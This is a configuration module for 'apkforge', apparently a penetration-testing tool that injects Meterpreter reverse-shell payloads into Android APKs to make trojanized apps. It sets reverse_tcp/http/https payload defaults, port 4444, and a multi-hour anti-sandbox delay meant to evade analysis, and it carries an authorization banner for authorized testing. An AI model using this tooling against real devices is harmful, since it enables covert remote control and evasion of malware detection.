"""Defaults and on-disk locations."""

from __future__ import annotations

from dataclasses import dataclass
from pathlib import Path

DEFAULT_PAYLOAD = "android/meterpreter/reverse_tcp"
DEFAULT_LPORT = 4444
KNOWN_PAYLOADS = (
    "android/meterpreter/reverse_tcp",
    "android/meterpreter/reverse_http",
    "android/meterpreter/reverse_https",
    "android/shell/reverse_tcp",
)

# Pipeline selection. `inline` is the legacy behaviour and stays the default:
# it needs no Android SDK, only apktool + msfvenom.
STAGE_MODES = ("inline", "encrypted")
DEFAULT_STAGE_MODE = "inline"

DEFAULT_ANTI_SANDBOX = "delay"
DEFAULT_SANDBOX_DELAY = 6 * 3600
DEFAULT_SANDBOX_JITTER = 2 * 3600

DEFAULT_MIN_API = 21

APKFORGE_DIR = Path.home() / ".apkforge"
DEFAULT_KEYSTORE = APKFORGE_DIR / "keystore.jks"
DEFAULT_KEY_ALIAS = "apkforge"
KS_PASS_ENV = "APKFORGE_KS_PASS"

# Package name of an msfvenom Android payload APK. Injecting into one of these
# is meaningless and the payload copy would overwrite the patched launcher.
METASPLOIT_PACKAGE = "com.metasploit.stage"

AUTHORIZATION_BANNER = """\
apkforge builds a trojanized APK by design.
Use it only against applications and devices you own, or for which you hold
written authorization (signed Rules of Engagement / program scope).
"""


@dataclass
class ForgeConfig:
    payload: str = DEFAULT_PAYLOAD
    lhost: str = ""
    lport: int = 4444
    output: Path | None = None
    activity: str | None = None
    keystore: Path | None = None
    alias: str = DEFAULT_KEY_ALIAS
    ks_pass: str | None = None
    dex_dir: str | None = None
    align: bool = True
    keep_workdir: bool = False
    authorized: bool = False
    run_handler: bool = False
    handler_out: Path | None = None
    report_out: Path | None = None
